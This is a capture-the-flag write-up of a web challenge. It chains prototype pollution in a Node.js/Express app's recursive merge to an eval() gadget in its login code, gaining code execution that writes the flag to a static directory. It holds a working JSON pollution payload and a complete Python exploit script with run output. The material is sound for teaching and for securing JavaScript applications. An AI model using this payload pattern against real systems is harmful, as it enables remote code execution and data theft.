---
title: "Pollution -- web"
date: "2026-05-30"
---

# Pollution | web | T2

**Flag:** `grey{Pr07otYp3_p01Lut1oN_i5_b4D_f0R_7He_3NV_46248f9f-f846-431d-86ac-9ed7dc0d1e7f}`

## Challenge

A Node.js/Express 4 social-profile web app (passport-local authentication, MongoDB via
`nedb`, multer for file uploads, hjs templates). Users can update bios, change passwords,
upload profile pictures, and import a bulk JSON list of users via a multipart form. The
source is provided in full (`handout/service/`). The flag is injected at startup via
`install-flag.sh` and exposed through `require('./secrets').flag`.

Connection: operator-launched frp instance, e.g.
`http://ace37390-229a-4e5a-920f-dcd9975564a0.challs.nusgreyhats.org/`
(local compose maps `:31467 -> 3000`).

## Recon

**Handout:** `handout/service/` -- full application source. Key files:

| File | Notes |
|---|---|
| `app.js` | Express app; registers `routes/user` and `routes/auth`; static-serves `public/` |
| `routes/user.js` | Profile endpoints + `POST /upload/users` (bulk import, unauthenticated) |
| `passport.js` | LocalStrategy; `authenticate()` fires on login |
| `options.js` | Minimal module: `{ port: process.env.PORT \|\| '3000' }` |
| `secrets.js` | Reads `SESSION_SECRET`, `PASSWORD_MAC_KEY`, `FLAG` from env; falls back to placeholder |
| `seed.js` | Inserts seeded users: `admin`, `alice`, `bob`, `carol` |
| `util.js` | HMAC-SHA256 password MAC; timing-safe verify |

**Triage observations:**

1. `routes/user.js` contains a hand-rolled recursive `merge(target, source)` used in the
   bulk-import path. There is no guard against the `__proto__` or `constructor` keys.
2. `passport.js` `authenticate()` checks `options.userAutoCreateTemplate` (a property read
   from the `options` module object). If truthy it wraps it in a template-literal function
   string and calls `eval()`. This property is not set anywhere in `options.js` -- it would
   only exist if something pollutes `Object.prototype`.
3. `POST /upload/users` is unauthenticated. It parses a JSON array, and for each item whose
   `lcUsername` matches an existing DB user it runs:
   `merge(Object.assign({}, user), item)`.
4. The static directory `public/images/profileImages/` is already served by
   `express.static`. If a file is written there it is directly GETtable.

The exploit shape is immediately clear: pollute -> eval gadget -> write flag to static dir
-> GET flag file.

## Vulnerability / key insight

### Prototype pollution in JavaScript

JavaScript objects are linked through a prototype chain. Every plain object has `__proto__`
pointing to `Object.prototype`, the root object shared by ALL objects in the process. If
code does a deep recursive merge without filtering the special keys `__proto__` and
`constructor`, a property set on the incoming `__proto__` is written directly onto
`Object.prototype` -- visible to every object in the process from that point on.

```
merge(target, { "__proto__": { "foo": "bar" } })
// evaluates:
//   target["__proto__"]["foo"] = "bar"
//   == Object.prototype.foo = "bar"
// => ({}).foo === "bar"  // true -- for ANY subsequent plain object
```

The vulnerable `merge` in `routes/user.js` (lines 30-43):

```js
function merge(target, source) {
  Object.keys(source).forEach((key) => {
    if (isObject(source[key])) {
      if (!target[key]) { target[key] = {}; }
      merge(target[key], source[key]);   // recurse -- no __proto__ guard
    } else {
      target[key] = source[key];
    }
  });
  return target;
}
```

When called as `merge(Object.assign({}, user), item)` with
`item = { "username": "alice", "__proto__": { "userAutoCreateTemplate": "<gadget>" } }`:

- `Object.keys(item)` includes `"__proto__"` when the JSON parser constructs the object
  (JSON.parse surfaces `__proto__` as an enumerable own key on the plain object).
- The recursion descends into `source["__proto__"]` and assigns its properties onto
  `target["__proto__"]` -- which is `Object.prototype`.
- After the call, `({}).userAutoCreateTemplate === "<gadget>"` is true process-wide.

### eval() gadget in passport.js

`passport.js` `authenticate()` (lines 21-29) runs when a login attempt fails to find the
user in the database:

```js
if (options.userAutoCreateTemplate) {          // reads Object.prototype via prototype chain
  const wrapperFunction = `(function() {
    const username = '${username}';
    const passport = '${password}';
    return \`${options.userAutoCreateTemplate}\`;   // template literal -> expands ${...}
  })()`;
  const newUser = JSON.parse(eval(wrapperFunction));  // eval in module scope
  ...
}
```

`options` is a plain object (`module.exports = { port: ... }`). After pollution,
`options.userAutoCreateTemplate` resolves via the prototype chain to whatever was planted on
`Object.prototype`. The template literal inside the eval expands `${...}` expressions --
importantly, `require` is in scope because the eval runs inside the `passport.js` module
closure. An attacker-controlled template like `${require('fs').writeFileSync(...)}` is
therefore arbitrary Node.js RCE, triggered by simply attempting to log in with a username
that does not exist in the database.

### Why the update branch is needed

The merge is only called on the update branch of the import loop (line 252):
`if (user) { ... merge(Object.assign({}, user), item); ... }`. The insert branch does
a plain `insertUser(item)` with no merge. So the polluting JSON payload must contain the
username of a seeded user (`alice`, `bob`, `carol`, or `admin`) so the DB lookup returns
a match and the update (merging) path runs.

### General technique

Whenever you see a hand-written deep-merge / recursive-assign / `_.merge`-style function
in JavaScript without explicit `__proto__` / `constructor` filtering, test for prototype
pollution. Standard probes: include `"__proto__": { "polluted": true }` in the source and
then check `({}).polluted` in a subsequent request. In Node.js the impact is process-wide
and permanent (for the lifetime of the instance), so a single successful write is enough.
Look for gadgets that read arbitrary object properties and execute or use them -- `eval`,
`require`, `exec`, template-engine render calls, and `Object.assign` targets are common
sinks. `options`-style config objects that are read later (not at module load time) are
prime gadgets because the pollution write happens BEFORE the gadget check is reached.

## Exploitation

### Step 1 -- pollute `Object.prototype.userAutoCreateTemplate`

Send a multipart POST to the unauthenticated `/upload/users` endpoint. The JSON body is a
single-element array whose item uses the `alice` username (seeded, guaranteed present) and
carries a `__proto__` property containing the RCE template.

The RCE payload uses `require('fs').writeFileSync` to write the flag -- loaded via
`require('./secrets').flag` in the passport module's scope -- into the static profile-images
directory where Express serves it as a plain file:

```
POST /upload/users   (multipart, field name: upload-users)

[{
  "username": "alice",
  "__proto__": {
    "userAutoCreateTemplate": "${require('fs').writeFileSync('/app/public/images/profileImages/pwn.txt', require('./secrets').flag)}"
  }
}]
```

Expected response: HTTP 302 redirect back (the route calls `res.redirect('back')`).

### Step 2 -- trigger the eval gadget

POST a login attempt with a username that does NOT exist in the database. When the DB
lookup returns `null`, the `authenticate()` function checks `options.userAutoCreateTemplate`
-- now truthy via prototype pollution -- builds the wrapper function string, and calls
`eval()`. The `${...}` expression inside the template expands and `writeFileSync` runs,
writing the flag bytes to `/app/public/images/profileImages/pwn.txt`.

```
POST /login

username=ghost1337&password=anything1
```

The login returns a 302 to `/login` (authentication failed) -- that is expected and
harmless.

### Step 3 -- retrieve the flag

The static directory is served at `/images/profileImages/`:

```
GET /images/profileImages/pwn.txt
```

Returns 200 with the flag text.

### Full solve script

```python
# solve/exploit.py
#!/usr/bin/env python3
"""
Pollution -- Grey Cat The Flag 2026 (web)

Vuln chain
----------
1. PROTOTYPE POLLUTION  (handout/service/routes/user.js:30-43, sink at :252)
   `merge(target, source)` recurses with no __proto__/constructor guard.
   The UNAUTHENTICATED route POST /upload/users (multipart field "upload-users")
   runs `merge(Object.assign({}, user), item)` ONLY when the imported user
   matches an existing user (update branch, user.js:250-253). A JSON payload
   `{"username":"alice","__proto__":{"userAutoCreateTemplate":"..."}}` therefore
   writes `userAutoCreateTemplate` onto Object.prototype globally.
   (Use a SEEDED user -- alice/bob/carol/admin from seed.js -- so the update
   branch runs, not the insert branch.)

2. RCE GADGET  (handout/service/passport.js:21-29)
   `options.userAutoCreateTemplate` is undefined by default. Once polluted it
   becomes truthy, so on a FAILED login (username not found) the code builds:
       (function(){ const username='...'; const passport='...';
                    return `<polluted template>`; })()
   and eval()s it. A `${...}` inside the polluted template executes in passport's
   module scope where `require` is live -> arbitrary Node code.

3. EXFIL -- write the flag (require('./secrets').flag) into the static avatar
   dir the app already serves, then GET it. Plaintext, char-safe for any flag.

Flow: pollute (no auth) -> trigger login (nonexistent user) -> GET static file.
"""
import sys
import json
import time
import requests

BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:31467"
BASE_URL = BASE_URL.rstrip("/")

# Existing seeded user so the merge/update branch runs.
TARGET_USER = "alice"
# Nonexistent login user (alphanumeric -> safe inside the raw `const username='...'`).
GHOST_USER = "ghost1337"
PWN_PATH = "/images/profileImages/pwn.txt"
REQUEST_TIMEOUT = 8

# RCE payload placed on Object.prototype.userAutoCreateTemplate.
# The ${...} executes in passport module scope (require is live there).
GADGET = (
    "${require('fs').writeFileSync("
    "'/app/public/images/profileImages/pwn.txt',"
    "require('./secrets').flag)}"
)


def pollute(s):
    payload = [{
        "username": TARGET_USER,
        "__proto__": {"userAutoCreateTemplate": GADGET},
    }]
    body = json.dumps(payload).encode()
    files = {"upload-users": ("users.json", body, "application/json")}
    r = s.post(
        f"{BASE_URL}/upload/users",
        files=files,
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
    )
    print(f"[*] /upload/users -> {r.status_code} {r.text[:120]!r}", flush=True)
    return r


def trigger(s):
    # Failed login (user not found) -> eval(template) -> writeFileSync runs.
    r = s.post(
        f"{BASE_URL}/login",
        data={"username": GHOST_USER, "password": "anything1"},
        allow_redirects=False,
        timeout=REQUEST_TIMEOUT,
    )
    print(f"[*] /login (trigger eval) -> {r.status_code}", flush=True)
    return r


def grab_flag(s):
    r = s.get(f"{BASE_URL}{PWN_PATH}", timeout=REQUEST_TIMEOUT)
    if r.status_code == 200 and "grey{" in r.text:
        return r.text.strip()
    print(f"[!] flag file fetch -> {r.status_code} {r.text[:120]!r}", flush=True)
    return None


def main():
    print(f"[*] Target: {BASE_URL}", flush=True)
    s = requests.Session()
    try:
        pollute(s)
        trigger(s)
        # Give the async eval/write a moment.
        for _ in range(10):
            flag = grab_flag(s)
            if flag:
                print(f"\n[+] FLAG: {flag}", flush=True)
                return 0
            time.sleep(0.5)
    except requests.RequestException as exc:
        print(f"[!] Network error: {exc}", flush=True)
        return 2
    print("\n[!] Failed to retrieve flag.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

**Run it:**

```
python3 solve/exploit.py http://ace37390-229a-4e5a-920f-dcd9975564a0.challs.nusgreyhats.org/
```

Live run output (abbreviated):

```
[*] Target: http://ace37390-...nusgreyhats.org
[*] /upload/users -> 302 b''
[*] /login (trigger eval) -> 302
[+] FLAG: grey{Pr07otYp3_p01Lut1oN_i5_b4D_f0R_7He_3NV_46248f9f-f846-431d-86ac-9ed7dc0d1e7f}
```

A direct re-hit of `GET /images/profileImages/pwn.txt` after the exploit confirmed the
same bytes -- the flag file persisted in the static directory for the lifetime of the
instance.

## Flag & lesson

`grey{Pr07otYp3_p01Lut1oN_i5_b4D_f0R_7He_3NV_46248f9f-f846-431d-86ac-9ed7dc0d1e7f}`

The chain is three steps, each individually well-known but effective in combination.
First, a hand-rolled recursive merge with no `__proto__` guard is the entire surface
needed: one unauthenticated POST is enough to write a property onto `Object.prototype`
for the whole Node.js process. Second, the `options` module object looks like a
closed namespace but it is a plain object, so its prototype chain reaches
`Object.prototype` -- any property read on it that was not set at module load time will
silently resolve to whatever was polluted. Third, an `eval` of an attacker-controlled
template literal in a module scope where `require` is live is arbitrary code execution,
not just value injection.

Reusable takeaways: (1) in JavaScript, if `merge`/`deepMerge`/`assign` recurses into
source keys without explicitly blocking `__proto__` and `constructor`, it is pollutable --
check every hand-written deep-merge; (2) the "trigger" for prototype-pollution gadgets is
often a later code path that reads an unknown property on a plain object -- login handlers,
template renderers, and config lookups are prime spots; (3) to verify pollution cleanly,
look for any JSON endpoint that accepts nested objects and check whether `({}).polluted`
becomes truthy in a follow-up request; (4) writing to a directory already served by
`express.static` is a clean, side-effect-free exfil channel that does not require a
separate reverse shell.
